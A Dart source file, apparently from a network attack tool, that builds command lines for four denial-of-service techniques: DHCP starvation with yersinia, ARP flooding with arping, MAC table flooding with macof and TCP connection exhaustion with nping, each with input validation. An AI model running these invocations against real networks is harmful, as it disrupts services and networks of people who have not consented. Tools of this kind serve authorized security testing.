import 'package:dry_devil/core/result/result.dart';
import 'package:dry_devil/modules/dos/entities/dos_run_config.dart';
import 'package:dry_devil/modules/dos/services/command_builder/dos_argv_support.dart';
import 'package:dry_devil/modules/dos/services/command_builder/i_dos_argv_builder.dart';

/// Builds resource-exhaustion invocations (DHCP, ARP, MAC table and TCP
/// connection table).
///
/// Numeric parameters default to the catalog values (ARP count 100, MAC count
/// 1000, TCP port 80 and rate 100). A present value that cannot be parsed or is
/// out of range fails as `dos_invalid_<field>`; builders never throw.
///
/// `duration` is intentionally absent from every argv: the process supervisor
/// stops the process when the configured time elapses.
final class ResourceExhaustionArgvBuilder implements IDosArgvBuilder {
  const ResourceExhaustionArgvBuilder();

  /// Upper bound shared by `count` and `rate` (catalog `max`).
  static const _maxBurst = 1000000;

  @override
  Result<List<String>> build(DosRunConfig config) {
    return switch (config.techniqueId) {
      'dhcp_starvation' => _dhcpStarvation(config),
      'arp_flood' => _arpFlood(config),
      'mac_flood' => _macFlood(config),
      'tcp_exhaustion' => _tcpExhaustion(config),
      _ => DosArgvSupport.invalid('technique'),
    };
  }

  Result<List<String>> _dhcpStarvation(DosRunConfig config) {
    final iface = _interface(config);
    if (iface == null) return DosArgvSupport.invalid('interface');

    return Success<List<String>>([
      'yersinia',
      'dhcp',
      '-attack',
      '1',
      '-interface',
      iface,
    ]);
  }

  Result<List<String>> _arpFlood(DosRunConfig config) {
    final iface = _interface(config);
    if (iface == null) return DosArgvSupport.invalid('interface');

    final target = DosArgvSupport.asString(config.target);
    if (target == null || !DosArgvSupport.isHost(target)) {
      return DosArgvSupport.invalid('target');
    }

    final count = DosArgvSupport.intParam(config, 'count', fallback: 100);
    if (!DosArgvSupport.inRange(count, min: 1, max: _maxBurst)) {
      return DosArgvSupport.invalid('count');
    }

    final interval = DosArgvSupport.intParam(config, 'interval', fallback: 1);
    if (!DosArgvSupport.inRange(interval, min: 1, max: 60)) {
      return DosArgvSupport.invalid('interval');
    }

    return Success<List<String>>([
      'arping',
      '-U',
      '-q',
      '-c',
      '$count',
      '-i',
      '$interval',
      '-I',
      iface,
      target,
    ]);
  }

  Result<List<String>> _macFlood(DosRunConfig config) {
    final iface = _interface(config);
    if (iface == null) return DosArgvSupport.invalid('interface');

    final count = DosArgvSupport.intParam(config, 'count', fallback: 1000);
    if (!DosArgvSupport.inRange(count, min: 1, max: _maxBurst)) {
      return DosArgvSupport.invalid('count');
    }

    return Success<List<String>>(['macof', '-i', iface, '-n', '$count']);
  }

  Result<List<String>> _tcpExhaustion(DosRunConfig config) {
    final target = DosArgvSupport.asString(config.target);
    if (target == null || !DosArgvSupport.isHost(target)) {
      return DosArgvSupport.invalid('target');
    }

    final port = DosArgvSupport.intParam(config, 'port', fallback: 80);
    if (!DosArgvSupport.isPort(port)) {
      return DosArgvSupport.invalid('port');
    }

    final rate = DosArgvSupport.intParam(config, 'rate', fallback: 100);
    if (!DosArgvSupport.inRange(rate, min: 1, max: _maxBurst)) {
      return DosArgvSupport.invalid('rate');
    }

    final count = DosArgvSupport.intParam(config, 'count', fallback: 100);
    if (!DosArgvSupport.inRange(count, min: 1, max: _maxBurst)) {
      return DosArgvSupport.invalid('count');
    }

    return Success<List<String>>([
      'nping',
      '--tcp-connect',
      '-p',
      '$port',
      '--rate',
      '$rate',
      '-c',
      '$count',
      target,
    ]);
  }

  String? _interface(DosRunConfig config) {
    final iface = DosArgvSupport.stringParam(config, 'interface');
    if (iface == null || !DosArgvSupport.isInterface(iface)) return null;
    return iface;
  }
}
